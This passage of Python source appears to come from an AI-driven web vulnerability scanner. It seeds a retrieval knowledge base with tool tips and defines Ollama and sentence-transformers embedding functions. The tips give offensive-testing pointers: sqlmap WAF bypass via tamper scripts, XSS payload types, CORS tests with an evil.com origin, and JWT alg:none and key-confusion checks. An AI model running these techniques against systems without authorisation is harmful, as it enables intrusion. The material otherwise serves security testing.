            {"tool_name": "sqlmap_url", "usage_pattern": "Test GET parameters for SQL injection", "tips": "Always include ?param=value in URL. Use --level=3 --risk=2 for thorough testing. Use --tamper for WAF bypass.", "common_errors": "URL without parameters, WAF blocking"},
            {"tool_name": "sqlmap_forms", "usage_pattern": "Auto-crawl and test all forms on a page", "tips": "Good for finding POST-based SQLi. Use --crawl=3 for deeper crawling.", "common_errors": "Timeout on large sites"},
            {"tool_name": "nuclei_scan", "usage_pattern": "Run template-based vulnerability scanning", "tips": "Use -severity critical,high for quick wins. Templates auto-update.", "common_errors": "Rate limiting, false positives on info severity"},
            {"tool_name": "gobuster_dir", "usage_pattern": "Directory bruteforce to find hidden paths", "tips": "Use -x php,html,txt,bak for common extensions. Try multiple wordlists.", "common_errors": "Blocked by WAF, slow on large wordlists"},
            {"tool_name": "xss_test", "usage_pattern": "Test parameter for reflected XSS", "tips": "Try multiple payloads: <script>, <img>, <svg>, event handlers. Check if output is HTML-encoded.", "common_errors": "Payload encoded/filtered by WAF"},
            # v4 new tool tips
            {"tool_name": "csrf_test", "usage_pattern": "Check forms for CSRF protection", "tips": "Look for missing CSRF tokens, SameSite cookie attribute. Test with POST requests.", "common_errors": "False positive when CSRF is in custom header"},
            {"tool_name": "cors_test", "usage_pattern": "Test CORS misconfiguration", "tips": "Try evil.com origin, null origin, subdomain reflection. Check Access-Control-Allow-Credentials.", "common_errors": "False positive when CORS only reflects non-credentialed"},
            {"tool_name": "jwt_test", "usage_pattern": "Test JWT vulnerabilities", "tips": "Check alg:none, HMAC/RSA confusion, weak secret. Decode with base64.", "common_errors": "Need valid JWT token first"},
            {"tool_name": "ssl_test", "usage_pattern": "Check SSL/TLS configuration", "tips": "Look for SSLv3, TLS 1.0/1.1, weak ciphers, expired certs.", "common_errors": "Port 443 may not be open"},
            {"tool_name": "graphql_test", "usage_pattern": "Test GraphQL endpoint security", "tips": "Try introspection query first. Check for excessive data exposure, nested query DoS.", "common_errors": "Endpoint not at /graphql"},
            {"tool_name": "multi_tool", "usage_pattern": "Run multiple tools in parallel", "tips": "Group independent recon tasks together. Max 5 tools at once. Good for initial recon phase.", "common_errors": "Don't mix dependent tools - results come back together"},
            {"tool_name": "set_auth", "usage_pattern": "Configure authentication for scanning", "tips": "Set cookies or Bearer token before testing authenticated endpoints.", "common_errors": "Cookie format should be key=value; key2=value2"},
            {"tool_name": "login_and_scan", "usage_pattern": "Auto-login and capture session", "tips": "Provide login URL, username, password. Cookies auto-captured for subsequent requests.", "common_errors": "Wrong form field names - check HTML first"},
        ]

        for t in tool_tips:
            self.add_tool_knowledge(**t)

        logger.info(f"[RAG] Knowledge base seeded: {len(techniques)} techniques, "
                    f"{len(cves)} CVEs, {len(tool_tips)} tool tips")


class OllamaEmbeddingFunction:
    """ChromaDB embedding function using Ollama's nomic-embed-text model.
    
    Has circuit-breaker: after first connection failure, returns zero vectors
    immediately without retrying (avoids ~40s delay per scan iteration).
    """

    def __init__(self, model: str = "nomic-embed-text", base_url: str = "http://localhost:11434"):
        self._model_name = model
        self.base_url = base_url.rstrip("/")
        self._ollama_down = False  # Circuit breaker flag
        self._failure_count = 0

    def name(self) -> str:
        """ChromaDB requires name() as a method."""
        return f"ollama_{self._model_name}"

    def __call__(self, input: list[str]) -> list[list[float]]:
        """Generate embeddings for a list of texts.
        
        Circuit breaker: if Ollama connection failed before, return zero vectors
        immediately without network calls. This prevents 40+ second delays.
        """
        import httpx

        # Circuit breaker — skip if Ollama is known to be down
        if self._ollama_down:
            return [[0.0] * 768 for _ in input]
        
        embeddings = []
        for text in input:
            try:
                resp = httpx.post(
                    f"{self.base_url}/api/embeddings",
                    json={"model": self._model_name, "prompt": text[:8000]},
                    timeout=25.0,  # allow first-request model load + GPU contention
                )
                resp.raise_for_status()
                embedding = resp.json().get("embedding", [])
                embeddings.append(embedding)
                # Reset failure count on success
                self._failure_count = 0
            except (httpx.ConnectError, httpx.ConnectTimeout, httpx.ReadTimeout,
                    httpx.TimeoutException, ConnectionRefusedError, OSError) as e:
                # A READ timeout (not just connect) also trips the breaker: on a 4GB GPU the
                # embedder competes with the worker model and times out repeatedly — retrying
                # 7x at 25s each just stalled the scan. Fail fast → zero vectors (degraded but
                # non-blocking); the init probe below prefers the CPU embedder when this happens.
                self._failure_count += 1
                if self._failure_count >= 1:
                    self._ollama_down = True
                    logger.warning(f"[RAG] Ollama embeddings unreachable/too slow (GPU busy?) — "
                                   f"disabling embeddings for this run ({type(e).__name__}).")
                    embeddings.append([0.0] * 768)
                    # Fill remaining with zero vectors immediately
                    remaining = len(input) - len(embeddings)
                    embeddings.extend([[0.0] * 768] * remaining)
                    return embeddings
                embeddings.append([0.0] * 768)
            except Exception as e:
                logger.error(f"[RAG] Embedding error: {e}")
                embeddings.append([0.0] * 768)
        
        return embeddings

    def embed_documents(self, input: list[str]) -> list[list[float]]:
        """ChromaDB calls this for batch document embedding."""
        return self.__call__(input)

    def embed_query(self, input: list[str]) -> list[list[float]]:
        """ChromaDB calls this for query embedding. Same as __call__."""
        return self.__call__(input)


class SentenceTransformerEmbeddingFunction:
    """Fallback embedding function using sentence-transformers (all-mpnet-base-v2).

    Used when Ollama is unavailable. Runs entirely locally (~420 MB model).
    Produces 768-dimensional embeddings natively — same as nomic-embed-text via
    Ollama, so ChromaDB collections stay dimension-consistent across providers.
    Avoids the cosine-similarity distortion that would occur when padding a
    384-dim model (all-MiniLM-L6-v2) with trailing zeros to 768 dims.
    """

    def __init__(self, model_name: str = "all-mpnet-base-v2"):
        self._model_name = model_name
        self._model = None
        self._available = None

    def is_available(self) -> bool:
        """Check if sentence-transformers is installed and model loads."""
        if self._available is not None:
            return self._available
        try:
            from sentence_transformers import SentenceTransformer
            self._model = SentenceTransformer(self._model_name)
            self._available = True
            return True
        except ImportError:
            logger.warning("[RAG] sentence-transformers not installed. pip install sentence-transformers")
            self._available = False
            return False
        except Exception as e:
            logger.warning(f"[RAG] sentence-transformers load error: {e}")
            self._available = False
            return False

    def name(self) -> str:
        return f"sentence_transformer_{self._model_name}"

    def __call__(self, input: list[str]) -> list[list[float]]:
        """Generate embeddings using sentence-transformers."""
        if not self._model:
            if not self.is_available():
                return [[0.0] * 768 for _ in input]

        try:
            embeddings = self._model.encode(
                [text[:8000] for text in input],
                show_progress_bar=False,
                normalize_embeddings=True,
            )
            # all-mpnet-base-v2 natively produces 768-dim vectors —
            # no padding required, cosine similarity is not distorted.
            return [emb.tolist() for emb in embeddings]
        except Exception as e:
            logger.error(f"[RAG] sentence-transformers embedding error: {e}")
            return [[0.0] * 768 for _ in input]

    def embed_documents(self, input: list[str]) -> list[list[float]]:
        return self.__call__(input)

    def embed_query(self, input: list[str]) -> list[list[float]]:
        return self.__call__(input)
